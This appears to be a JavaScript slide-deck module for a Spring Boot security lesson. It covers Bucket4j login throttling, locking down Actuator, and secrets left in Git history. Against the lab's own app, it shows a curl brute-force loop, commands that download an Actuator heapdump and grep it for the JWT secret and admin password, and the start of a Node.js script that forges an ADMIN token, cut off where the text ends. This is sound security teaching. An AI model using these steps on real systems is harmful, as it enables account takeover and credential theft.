/**
 * sb-10-5 — Spring Boot · Chapter 10 · Lesson 10.5 "Rate limiting, secrets and Actuator exposure" (slide EN).
 * Nguồn: ngu-canh/bai-web.html (Spring Boot 4.1.2, Bucket4j 8.14.0, gitleaks 8.30.1).
 */
import { lamDeck, java, js, sql, term, bang, two, cot, box, steps, icards, iconSvg, vsd, c } from './_sb-chung.mjs';

export const deck = {
  key: 'sb-10-5',
  code: 'SB 10.5',
  title: 'Rate limiting, secrets and Actuator exposure',
  sub: 'Bucket4j login throttling · Actuator heapdump · Git history & secret rotation',
};

/* SVG 1 — Ba ví dụ đời thường: ATM nuốt thẻ, phòng kỹ thuật mở tủ khoá tổng, sổ chung gạch mã két. */
const everydaySvg = () => `<svg viewBox="0 0 1110 296" width="1110" height="296" font-family="Arial">
  <!-- Panel 1: ATM -->
  <rect x="4" y="4" width="348" height="288" rx="14" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <rect x="128" y="22" width="100" height="82" rx="10" fill="#fff" stroke="#336791" stroke-width="2.5"/>
  <rect x="142" y="34" width="72" height="30" rx="4" fill="#dbe7f3" stroke="#336791" stroke-width="1.5"/>
  <text x="178" y="55" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b" font-family="Menlo,monospace">X X X</text>
  <rect x="146" y="76" width="64" height="8" rx="3" fill="#336791"/>
  <rect x="158" y="84" width="40" height="14" rx="2" fill="#e08a1e"/>
  <text x="178" y="138" text-anchor="middle" font-size="22" font-weight="800" fill="#245077">ATM card swallow</text>
  <text x="178" y="168" text-anchor="middle" font-size="17" fill="#404040">3 wrong PINs → card kept</text>
  <text x="178" y="194" text-anchor="middle" font-size="16" fill="#666">10,000 PINs, still hopeless</text>
  <rect x="46" y="222" width="264" height="44" rx="8" fill="#336791"/>
  <text x="178" y="250" text-anchor="middle" font-size="18" font-weight="700" fill="#fff">→ Rate limiting (429)</text>

  <!-- Panel 2: Maintenance room -->
  <rect x="381" y="4" width="348" height="288" rx="14" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <rect x="505" y="22" width="100" height="82" rx="10" fill="#fff" stroke="#e08a1e" stroke-width="2.5"/>
  <line x1="555" y1="22" x2="555" y2="104" stroke="#e08a1e" stroke-width="2" stroke-dasharray="4 3"/>
  <circle cx="530" cy="48" r="9" fill="none" stroke="#b85a2b" stroke-width="2.5"/>
  <line x1="530" y1="57" x2="530" y2="84" stroke="#b85a2b" stroke-width="2.5"/>
  <line x1="530" y1="74" x2="539" y2="74" stroke="#b85a2b" stroke-width="2.5"/>
  <circle cx="580" cy="48" r="9" fill="none" stroke="#c0392b" stroke-width="2.5"/>
  <line x1="580" y1="57" x2="580" y2="84" stroke="#c0392b" stroke-width="2.5"/>
  <line x1="580" y1="74" x2="589" y2="74" stroke="#c0392b" stroke-width="2.5"/>
  <text x="555" y="138" text-anchor="middle" font-size="22" font-weight="800" fill="#b85a2b">Maintenance room</text>
  <text x="555" y="168" text-anchor="middle" font-size="17" fill="#404040">Cabinet of master keys left open</text>
  <text x="555" y="194" text-anchor="middle" font-size="16" fill="#666">One open door unlocks every office</text>
  <rect x="423" y="222" width="264" height="44" rx="8" fill="#b85a2b"/>
  <text x="555" y="250" text-anchor="middle" font-size="18" font-weight="700" fill="#fff">→ Actuator exposure</text>

  <!-- Panel 3: Shared notebook -->
  <rect x="758" y="4" width="348" height="288" rx="14" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <rect x="866" y="22" width="66" height="82" rx="6" fill="#fff" stroke="#c0392b" stroke-width="2.5"/>
  <rect x="932" y="22" width="66" height="82" rx="6" fill="#fff" stroke="#c0392b" stroke-width="2.5"/>
  <text x="899" y="52" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b" font-family="Menlo,monospace">p.1</text>
  <text x="899" y="80" text-anchor="middle" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">7391</text>
  <text x="965" y="52" text-anchor="middle" font-size="16" font-weight="700" fill="#777" font-family="Menlo,monospace">p.2</text>
  <line x1="944" y1="74" x2="986" y2="74" stroke="#888" stroke-width="2.5"/>
  <line x1="944" y1="68" x2="986" y2="80" stroke="#c0392b" stroke-width="2"/>
  <text x="932" y="138" text-anchor="middle" font-size="22" font-weight="800" fill="#a52a1d">Shared notebook</text>
  <text x="932" y="168" text-anchor="middle" font-size="17" fill="#404040">Safe code crossed out on page 2</text>
  <text x="932" y="194" text-anchor="middle" font-size="16" fill="#666">Page 1 is still in the book</text>
  <rect x="800" y="222" width="264" height="44" rx="8" fill="#c0392b"/>
  <text x="932" y="250" text-anchor="middle" font-size="18" font-weight="700" fill="#fff">→ Secret in Git history</text>
</svg>`;

/* SVG 2 — Luồng Bucket4j: Servlet filter trước Spring Security với 2 xô (IP + username). */
const bucketSvg = () => `<svg viewBox="0 0 1110 308" width="1110" height="308" font-family="Arial">
  <defs>
    <marker id="arB" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#336791"/></marker>
    <marker id="arG" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
    <marker id="arR" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
  </defs>
  <!-- Filter boundary -->
  <rect x="218" y="6" width="600" height="176" rx="14" fill="#fffaf5" stroke="#e08a1e" stroke-width="2" stroke-dasharray="7 5"/>
  <text x="518" y="28" text-anchor="middle" font-size="16" font-weight="800" fill="#b85a2b">Servlet Filter · HIGHEST_PRECEDENCE · refillGreedy(n, 1 min)</text>

  <!-- Incoming request -->
  <rect x="6" y="62" width="182" height="86" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="97" y="98" text-anchor="middle" font-size="18" font-weight="800" fill="#245077">POST /auth/login</text>
  <text x="97" y="126" text-anchor="middle" font-size="16" fill="#555">IP + JSON body</text>
  <line x1="190" y1="105" x2="232" y2="105" stroke="#336791" stroke-width="3" marker-end="url(#arB)"/>

  <!-- Bucket 1: Per-IP -->
  <rect x="240" y="44" width="252" height="122" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="366" y="72" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">1. Per-IP bucket</text>
  <text x="366" y="98" text-anchor="middle" font-size="17" font-weight="700" fill="#404040">20 tokens / min</text>
  <circle cx="310" cy="122" r="7" fill="#e08a1e"/><circle cx="332" cy="122" r="7" fill="#e08a1e"/><circle cx="354" cy="122" r="7" fill="#e08a1e"/><circle cx="376" cy="122" r="7" fill="#e08a1e"/><circle cx="398" cy="122" r="7" fill="#e08a1e" opacity=".35"/><circle cx="420" cy="122" r="7" fill="#e08a1e" opacity=".2"/>
  <text x="366" y="152" text-anchor="middle" font-size="16" fill="#666">blocks password spraying</text>

  <line x1="494" y1="105" x2="544" y2="105" stroke="#336791" stroke-width="3" marker-end="url(#arB)"/>
  <text x="519" y="94" text-anchor="middle" font-size="16" font-weight="700" fill="#2f7d4f">ok</text>

  <!-- Bucket 2: Per-Username -->
  <rect x="552" y="44" width="256" height="122" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="680" y="72" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">2. Per-user bucket</text>
  <text x="680" y="98" text-anchor="middle" font-size="17" font-weight="700" fill="#404040">5 tokens / min</text>
  <circle cx="636" cy="122" r="7" fill="#336791"/><circle cx="658" cy="122" r="7" fill="#336791"/><circle cx="680" cy="122" r="7" fill="#336791"/><circle cx="702" cy="122" r="7" fill="#336791" opacity=".35"/><circle cx="724" cy="122" r="7" fill="#336791" opacity=".2"/>
  <text x="680" y="152" text-anchor="middle" font-size="16" fill="#666">stops 1-account brute force</text>

  <!-- Pass to Spring Security -->
  <line x1="810" y1="105" x2="862" y2="105" stroke="#2f7d4f" stroke-width="3" marker-end="url(#arG)"/>
  <text x="842" y="94" text-anchor="middle" font-size="16" font-weight="700" fill="#2f7d4f">ok</text>
  <rect x="870" y="56" width="234" height="98" rx="12" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="987" y="92" text-anchor="middle" font-size="19" font-weight="800" fill="#1f6b40">Spring Security</text>
  <text x="987" y="118" text-anchor="middle" font-size="17" fill="#404040">+ Controller &amp; BCrypt</text>
  <text x="987" y="142" text-anchor="middle" font-size="16" fill="#1f6b40">X-RateLimit-Remaining</text>

  <!-- Reject paths -->
  <line x1="366" y1="168" x2="366" y2="212" stroke="#c0392b" stroke-width="3" stroke-dasharray="6 4" marker-end="url(#arR)"/>
  <line x1="680" y1="168" x2="680" y2="212" stroke="#c0392b" stroke-width="3" stroke-dasharray="6 4" marker-end="url(#arR)"/>
  <text x="378" y="200" font-size="16" font-weight="700" fill="#c0392b">empty</text>
  <text x="692" y="200" font-size="16" font-weight="700" fill="#c0392b">empty</text>

  <rect x="218" y="220" width="606" height="80" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="521" y="253" text-anchor="middle" font-size="21" font-weight="800" fill="#a52a1d">HTTP 429 Too Many Requests</text>
  <text x="521" y="282" text-anchor="middle" font-size="17" fill="#404040">Retry-After (sec) · ProblemDetail JSON · skips BCrypt</text>
</svg>`;

/* SVG 3 — Chuỗi tấn công Actuator: heapdump 74 MB → strings → ký JWT ADMIN → HTTP 200. */
const attackChainSvg = () => `<svg viewBox="0 0 1110 198" width="1110" height="198" font-family="Arial">
  <defs><marker id="arAtk" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker></defs>
  <!-- Step 1 -->
  <rect x="4" y="14" width="240" height="168" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <rect x="4" y="14" width="240" height="38" rx="10" fill="#c0392b"/>
  <text x="124" y="39" text-anchor="middle" font-size="17" font-weight="800" fill="#fff">1. Download heapdump</text>
  <text x="124" y="84" text-anchor="middle" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">/actuator/heapdump</text>
  <text x="124" y="116" text-anchor="middle" font-size="18" font-weight="800" fill="#c0392b">74 MB in 485 ms</text>
  <text x="124" y="146" text-anchor="middle" font-size="16" fill="#555">no login required</text>

  <line x1="246" y1="98" x2="284" y2="98" stroke="#c0392b" stroke-width="3.5" marker-end="url(#arAtk)"/>

  <!-- Step 2 -->
  <rect x="292" y="14" width="240" height="168" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <rect x="292" y="14" width="240" height="38" rx="10" fill="#e08a1e"/>
  <text x="412" y="39" text-anchor="middle" font-size="17" font-weight="800" fill="#fff">2. Read JVM strings</text>
  <text x="412" y="84" text-anchor="middle" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">strings heap.hprof</text>
  <text x="412" y="116" text-anchor="middle" font-size="16" font-weight="700" fill="#b85a2b" font-family="Menlo,monospace">LABFLOW_JWT_SECRET</text>
  <text x="412" y="146" text-anchor="middle" font-size="16" fill="#555">+ admin pwd &amp; {bcrypt}</text>

  <line x1="534" y1="98" x2="572" y2="98" stroke="#c0392b" stroke-width="3.5" marker-end="url(#arAtk)"/>

  <!-- Step 3 -->
  <rect x="580" y="14" width="240" height="168" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <rect x="580" y="14" width="240" height="38" rx="10" fill="#336791"/>
  <text x="700" y="39" text-anchor="middle" font-size="17" font-weight="800" fill="#fff">3. Forge HS256 JWT</text>
  <text x="700" y="84" text-anchor="middle" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">node ky.mjs "&lt;key&gt;"</text>
  <text x="700" y="116" text-anchor="middle" font-size="16" font-weight="700" fill="#245077" font-family="Menlo,monospace">sub=admin [ADMIN]</text>
  <text x="700" y="146" text-anchor="middle" font-size="16" fill="#555">valid HMAC signature</text>

  <line x1="822" y1="98" x2="860" y2="98" stroke="#c0392b" stroke-width="3.5" marker-end="url(#arAtk)"/>

  <!-- Step 4 -->
  <rect x="868" y="14" width="238" height="168" rx="12" fill="#fdf0ee" stroke="#a52a1d" stroke-width="3"/>
  <rect x="868" y="14" width="238" height="38" rx="10" fill="#a52a1d"/>
  <text x="987" y="39" text-anchor="middle" font-size="17" font-weight="800" fill="#fff">4. Open admin API</text>
  <text x="987" y="84" text-anchor="middle" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">GET /bookings?…</text>
  <text x="987" y="122" text-anchor="middle" font-size="24" font-weight="800" fill="#c0392b">HTTP 200 OK</text>
  <text x="987" y="152" text-anchor="middle" font-size="16" fill="#555">full admin data returned</text>
</svg>`;

/* SVG 4 — Tách cổng Actuator: cổng 8080 công khai vs cổng 8081 nội bộ (profile actdung). */
const actuatorFixSvg = () => `<svg viewBox="0 0 1110 198" width="1110" height="198" font-family="Arial">
  <defs>
    <marker id="arP" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#336791"/></marker>
    <marker id="arI" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
  </defs>
  <!-- Public row -->
  <rect x="4" y="6" width="212" height="82" rx="10" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="110" y="39" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">Public Internet</text>
  <text x="110" y="67" text-anchor="middle" font-size="16" fill="#555">browsers &amp; attackers</text>
  <line x1="218" y1="47" x2="264" y2="47" stroke="#336791" stroke-width="3" marker-end="url(#arP)"/>

  <rect x="272" y="6" width="308" height="82" rx="10" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="426" y="39" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">Port 8080 · App API</text>
  <text x="426" y="67" text-anchor="middle" font-size="16" fill="#555">No Actuator endpoints here</text>
  <line x1="582" y1="47" x2="626" y2="47" stroke="#336791" stroke-width="3" marker-end="url(#arP)"/>

  <rect x="634" y="6" width="472" height="82" rx="10" fill="#fffaf5" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="652" y="38" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">/actuator/health → 404</text>
  <text x="652" y="68" font-size="16" font-weight="700" fill="#c0392b" font-family="Menlo,monospace">/env, /heapdump → 401 <tspan font-family="Arial" font-weight="400" fill="#555">(security runs first)</tspan></text>

  <!-- Private row -->
  <rect x="4" y="108" width="212" height="82" rx="10" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="110" y="141" text-anchor="middle" font-size="19" font-weight="800" fill="#1f6b40">Internal network</text>
  <text x="110" y="169" text-anchor="middle" font-size="16" fill="#555">LB &amp; Prometheus</text>
  <line x1="218" y1="149" x2="264" y2="149" stroke="#2f7d4f" stroke-width="3" marker-end="url(#arI)"/>

  <rect x="272" y="108" width="308" height="82" rx="10" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="426" y="141" text-anchor="middle" font-size="19" font-weight="800" fill="#1f6b40">Port 8081 · Management</text>
  <text x="426" y="169" text-anchor="middle" font-size="16" fill="#555">Not published in Docker / K8s</text>
  <line x1="582" y1="149" x2="626" y2="149" stroke="#2f7d4f" stroke-width="3" marker-end="url(#arI)"/>

  <rect x="634" y="108" width="472" height="82" rx="10" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="652" y="140" font-size="16" font-weight="700" fill="#1f6b40" font-family="Menlo,monospace">/health → 200 <tspan font-family="Arial" font-weight="400" fill="#555">(status) · +ADMIN → db, /metrics</tspan></text>
  <text x="652" y="170" font-size="16" font-weight="700" fill="#a52a1d" font-family="Menlo,monospace">/env, /heapdump → 401 <tspan font-family="Arial" font-weight="400" fill="#555">(not exposed at all)</tspan></text>
</svg>`;

/* SVG 5 — Lịch sử Git: commit 1 chứa khoá thật, commit 2 đổi sang biến môi trường nhưng gitleaks vẫn bắt commit 1. */
const gitHistorySvg = () => `<svg viewBox="0 0 1110 164" width="1110" height="164" font-family="Arial">
  <defs>
    <marker id="arGit" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#404040"/></marker>
    <marker id="arScan" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
  </defs>
  <!-- Commit 1 -->
  <rect x="4" y="6" width="340" height="106" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="174" y="33" text-anchor="middle" font-size="18" font-weight="800" fill="#a52a1d">Commit 1 · add JWT config</text>
  <text x="174" y="62" text-anchor="middle" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">labflow.jwt.secret=&lt;real&gt;</text>
  <text x="174" y="92" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">frozen in .git object store</text>

  <line x1="346" y1="59" x2="388" y2="59" stroke="#404040" stroke-width="3" marker-end="url(#arGit)"/>

  <!-- Commit 2 -->
  <rect x="396" y="6" width="352" height="106" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="572" y="33" text-anchor="middle" font-size="18" font-weight="800" fill="#b85a2b">Commit 2 · move to env var</text>
  <text x="572" y="62" text-anchor="middle" font-size="16" font-weight="700" fill="#262626" font-family="Menlo,monospace">secret=\${LABFLOW_JWT_SECRET}</text>
  <text x="572" y="92" text-anchor="middle" font-size="16" fill="#555">working tree looks completely clean</text>

  <line x1="750" y1="59" x2="792" y2="59" stroke="#404040" stroke-width="3" marker-end="url(#arGit)"/>

  <!-- Gitleaks -->
  <rect x="800" y="6" width="306" height="106" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="953" y="33" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">gitleaks git /repo</text>
  <text x="953" y="62" text-anchor="middle" font-size="17" fill="#404040">2 commits · 54.4 ms</text>
  <text x="953" y="92" text-anchor="middle" font-size="17" font-weight="800" fill="#c0392b">1 leak found (entropy 4.74)</text>

  <!-- Scan arc back to Commit 1 -->
  <path d="M953,114 L953,146 L174,146 L174,118" fill="none" stroke="#c0392b" stroke-width="2.5" stroke-dasharray="6 4" marker-end="url(#arScan)"/>
  <rect x="366" y="130" width="418" height="28" rx="6" fill="#fff"/>
  <text x="575" y="150" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">reads full Git history — Commit 1 exposed</text>
</svg>`;

/* Icon nét mảnh dùng cho icards */
const icoLock = iconSvg('<rect x="5" y="11" width="14" height="10" rx="2"/><path d="M8 11V7a4 4 0 0 1 8 0v4"/><line x1="12" y1="15" x2="12" y2="17"/>', '#c0392b', 42);
const icoServers = iconSvg('<rect x="3" y="4" width="18" height="6" rx="2"/><rect x="3" y="14" width="18" height="6" rx="2"/><line x1="7" y1="7" x2="7.01" y2="7"/><line x1="7" y1="17" x2="7.01" y2="17"/>', '#336791', 42);
const icoProxy = iconSvg('<circle cx="12" cy="12" r="9"/><path d="M3 12h18"/><path d="M12 3a14 14 0 0 1 0 18"/><path d="M12 3a14 14 0 0 0 0 18"/>', '#e08a1e', 42);
const icoClock = iconSvg('<circle cx="12" cy="12" r="9"/><polyline points="12 7 12 12 15 15"/>', '#2f7d4f', 42);
const icoAlert = iconSvg('<path d="M10.3 3.9L1.8 18a2 2 0 0 0 1.7 3h17a2 2 0 0 0 1.7-3L13.7 3.9a2 2 0 0 0-3.4 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/>', '#c0392b', 42);
const icoKey = iconSvg('<circle cx="7.5" cy="15.5" r="4.5"/><path d="M21 2l-9.6 9.6"/><path d="M15.5 7.5l3 3"/><path d="M18 5l2.5 2.5"/>', '#b85a2b', 42);

export const slides = lamDeck({ chuong: "Chapter 10 — The hacker's view", bai: '10.5' }, [
  /* 1 — Cover */
  {
    cover: true,
    t: 'Rate limiting, secrets<br>&amp; Actuator exposure',
    sub: 'Bucket4j login throttling · Actuator heapdump to forged JWT<br>· secrets in Git history &amp; rotation',
  },

  /* 2 — Learning goals */
  {
    t: 'What you will get from this lesson',
    to: true,
    giua: true,
    body: `
<ul>
  <li>Why <b>BCrypt</b> alone cannot stop login brute force — and how a <b>Bucket4j</b> filter blocks it</li>
  <li>How an exposed <b>Actuator heap dump</b> (74 MB) leaks the JWT signing key and lets an attacker forge an <b>ADMIN</b> token</li>
  <li>How to lock down Actuator on a <b>private port (8081)</b> with minimal exposure</li>
  <li>Why a "deleted" secret stays in <b>Git history</b> — and why <b>rotation</b> comes first</li>
  <li>Real incidents (<b>Volkswagen/Cariad 2024</b>, <b>Uber 2016</b>), Spring Boot vs Node.js, and production rules</li>
</ul>
${box('Three mistakes outside any controller', 'None of these vulnerabilities live in your business logic — they live in servlet filters, Actuator config, and Git history.', 'lam')}`,
  },

  /* 3 — Everyday life first */
  {
    t: 'Everyday life first: three operational traps',
    body: `
${everydaySvg()}
<p style="font-size:23px;margin:0">Each failure bypasses your normal rules: unlimited guesses defeat a short secret, one unlocked utility room opens every door, and crossing out a secret on page 2 leaves page 1 intact.</p>
${box('Why attackers love these three', 'Teams spend weeks securing controllers and SQL queries, then leave login unthrottled, Actuator open, or a key sitting in an older commit.', 'xanh')}`,
  },

  /* 4 — Part 1: unlimited brute force */
  {
    t: 'Part 1 — a login that answers every guess',
    body: `
<p style="font-size:22px;margin:0">An attacker tries <b>100 likely passwords</b> for An (${c('SE180124')}); the real password sits at line 87:</p>
${term(`########## không giới hạn
$ while read pw; do curl -s -o /dev/null -w "%{http_code}\\n" -X POST /auth/login \\
    -d "{\\"username\\":\\"SE180124\\",\\"password\\":\\"$pw\\"}"
  done < 100-mat-khau.txt | sort | uniq -c
         1 200
        86 401
   thời gian: 6343 ms`, { sm: true, hl: [5, 7] })}
${two(
  box('15 guesses/sec — even with BCrypt', '86 wrong tries, then the real password in <b>6.5 seconds</b>. Even at ~60 ms per BCrypt check, one laptop makes <b>1.3 million guesses/day</b>.', 'do2'),
  box('Slow hashing ≠ login protection', 'BCrypt protects <b>stolen hashes</b> offline. It does not protect an online login endpoint — real attacks run leaked wordlists across many machines.', 'lam')
)}`,
  },

  /* 5 — Bucket4j two-bucket architecture (SVG) */
  {
    t: 'Bucket4j: one bucket per username, one per IP',
    body: `
${bucketSvg()}
${two(
  box('1. Why per-IP (20/min)?', 'Stops <b>password spraying</b> — one machine trying one common password across dozens of accounts to stay under every per-user limit.', ''),
  box('2. Why per-username (5/min)?', 'Stops brute force aimed at <b>one account</b> — even if guesses arrive from many IP addresses. Tokens refill steadily via ' + c('refillGreedy') + '.', 'lam')
)}`,
  },

  /* 6 — Bucket4j filter Java code */
  {
    t: 'Writing the Bucket4j filter ahead of Spring Security',
    body: `
${java(`@Bean FilterRegistrationBean<Filter> gioiHanFilter(JsonMapper json,
    @Value("\${c10.rl.ten:5}") int moiTen, @Value("\${c10.rl.ip:20}") int moiIp) {
  Map<String, Bucket> theoTen = new ConcurrentHashMap<>(), theoIp = new ConcurrentHashMap<>();
  Filter f = (req, res, chain) -> {
    HttpServletRequest r = (HttpServletRequest) req;
    byte[] body = r.getInputStream().readAllBytes(); // read once, replay via BodyDaDoc
    String ten = String.valueOf(json.readTree(body).path("username").asString("")).toLowerCase();
    Bucket bTen = theoTen.computeIfAbsent(ten, k -> xo(moiTen));
    Bucket bIp = theoIp.computeIfAbsent(r.getRemoteAddr(), k -> xo(moiIp));
    ConsumptionProbe p = bIp.tryConsumeAndReturnRemaining(1);
    if (p.isConsumed()) p = bTen.tryConsumeAndReturnRemaining(1); // !consumed ⇒ 429`, { sm: true, hl: [6, 10, 11] })}
${java(`static Bucket xo(int n) { // refillGreedy: refills token-by-token over 1 minute
  return Bucket.builder().addLimit(Bandwidth.builder()
    .capacity(n).refillGreedy(n, Duration.ofMinutes(1)).build()).build(); }`, { sm: true, hl: [3] })}
${box('Replay the request body + run first', 'An ' + c('HttpServletRequest') + ' stream can be read only once: wrap ' + c('new BodyDaDoc(r, body)') + ' for the controller. Register on ' + c('/auth/login') + ' with ' + c('Ordered.HIGHEST_PRECEDENCE') + '.', 'lam')}`,
  },

  /* 7 — Rate limiter output & the UTF-8 trap */
  {
    t: 'Rate limiter in action — and the UTF-8 bug',
    body: `
${two(
  term(`# c10.rl=true (5/min user, 20/min IP)
$ (same 100-password loop)
         5 401
        95 429
   thời gian: 1269 ms

# Spraying: 25 accounts, 1 try each, 1 IP
        20 401
         5 429`, { sm: true, hl: [4, 9] }),
  cot(
    box('Faster loop (1.3 s) & line 87 never reached', 'Five 401s, then <b>95 refusals</b>. Every 429 returns before BCrypt runs, saving CPU too. Spraying hits the 20/min IP cap.', 'xanh'),
    box('Headers for well-behaved clients', c('Retry-After') + ' rounds wait time <b>UP</b> to whole seconds; allowed calls set ' + c('X-RateLimit-Remaining') + '.', 'lam')
  )
)}
${vsd(
  `<p style="font-size:18px;margin:0">Direct servlet write bypasses Spring converters → ISO-8859-1:</p>
   <p style="font-size:16px;margin:6px 0 0;font-family:Menlo,monospace;overflow-wrap:anywhere">Content-Type: application/problem+json;charset=ISO-8859-1<br>{"title":"Too Many Requests","status":429,"detail":"th? l?i sau 1 gi\uFFFDy"}</p>`,
  `<p style="font-size:18px;margin:0">Call ${c('w.setCharacterEncoding("UTF-8")')} before ${c('getWriter()')}:</p>
   <p style="font-size:16px;margin:6px 0 0;font-family:Menlo,monospace;overflow-wrap:anywhere">Retry-After: 2 · Content-Type: …;charset=UTF-8<br>{"title":"Too Many Requests","status":429,"detail":"thử lại sau 2 giây"}</p>`,
  '✗ Without setCharacterEncoding("UTF-8")',
  '✓ Explicit UTF-8 ProblemDetail'
)}`,
  },

  /* 8 — Rate-limiting design choices */
  {
    t: 'Four design choices around rate limiting',
    body: `
${icards([
  [icoLock, "Limit, don't lock", 'Hard-locking an account after N failures lets anyone lock out any student the night before an exam. Slow down per user and per IP; alert on volume.'],
  [icoServers, 'Memory is per instance', 'In-memory buckets live in one JVM. Three instances behind a load balancer give attackers <b>3× budget</b>, and restart wipes it. Share state in <b>Redis</b> (Ch 13) or limit at the gateway.'],
  [icoProxy, 'Get the real client IP', 'Behind a reverse proxy, ' + c('getRemoteAddr()') + ' is the proxy for everyone — one bucket for the whole school. Set ' + c('server.forward-headers-strategy') + ' and trust ' + c('X-Forwarded-For') + ' <b>only</b> from your proxy.'],
  [icoClock, 'Not only /auth/login', 'Also throttle registration, password reset, OTP checks, and expensive searches — lesson 10.3 showed ' + c('pg_sleep') + ' holding a DB connection for a minute.'],
], 2, { fs: 19 })}
${box('OWASP API4:2023 — Unrestricted Resource Consumption', 'Rate limits protect both authentication (credential stuffing / brute force) and backend capacity (CPU, DB pools, threads).', 'lam')}`,
  },

  /* 9 — Part 2: Actuator exposure */
  {
    t: 'Part 2 — Actuator: the unlocked maintenance room',
    body: `
${sql(`# Common mistake: "expose all Actuator endpoints" + .requestMatchers("/actuator/**").permitAll()
management.endpoints.web.exposure.include=*
# Boot 4.1.2: include=* still returns 404 on /heapdump — people copy this line to "fix" it:
management.endpoint.heapdump.access=unrestricted`, { lang: 'properties', sm: true, hl: [2, 4] })}
${term(`$ curl -s /actuator | jq "._links | keys | length"
21
$ curl -s /actuator/env | jq -c ".propertySources[] | .properties.LABFLOW_JWT_SECRET // empty"
{"origin":"System Environment Property \\"LABFLOW_JWT_SECRET\\"","value":"******"}
$ curl -s /actuator/mappings | grep -o "/v0/[a-z/{}]*" | sort -u
/v0/bookings/mine
/v0/bookings/search
/v0/bookings/{id}/approve
…`, { sm: true, hl: [2, 4] })}
${two(
  box('Boot 4.1.2 safeguard bypassed', c('include=*') + ' exposes 20 endpoints <b>without</b> heapdump (404). Adding ' + c('access=unrestricted') + ' opens the 21st; ' + c('/mappings') + ' lists every route.', 'do2'),
  box('/env masking is not enough', 'Since Boot 3, ' + c('show-values') + ' defaults to ' + c('never') + ' (' + c('"******"') + ') — irrelevant once ' + c('/heapdump') + ' is open.', 'lam')
)}`,
  },

  /* 10 — Attack chain: heapdump to forged JWT (SVG) */
  {
    t: 'Attack chain: 74 MB heap dump → JWT signing key',
    body: `
${attackChainSvg()}
${term(`$ time curl -s -o heap.hprof /actuator/heapdump && ls -lh heap.hprof
   tải xong sau 485 ms · 74M
$ strings heap.hprof | grep -m1 -A1 "^LABFLOW_JWT_SECRET"
LABFLOW_JWT_SECRET!
c10-bi-mat-k…(bài che bớt)!
$ strings heap.hprof | grep -m1 -A1 "^LABFLOW_ADMIN_PASSWORD"
LABFLOW_ADMIN_PASSWORD!
Admi…(bài che bớt)!
$ strings heap.hprof | grep -c "{bcrypt}"
1`, { sm: true, hl: [2, 5, 8, 10] })}`,
  },

  /* 11 — Forging the ADMIN JWT */
  {
    t: 'Forging an ADMIN token in 6 lines of Node.js',
    body: `
${js(`// 10.5 — with the leaked HS256 secret, mint a valid ADMIN token (node/ky.mjs)
import crypto from 'node:crypto';
const b64 = (o) => Buffer.from(typeof o === 'string' ? o : JSON.stringify(o)).toString('base64url');
const now = Math.floor(Date.now() / 1000);
const dau = b64({ alg: 'HS256' }) + '.' + b64({
  iss: 'labflow', sub: 'admin', roles: ['ADMIN'], iat: now, exp: now + 900 });
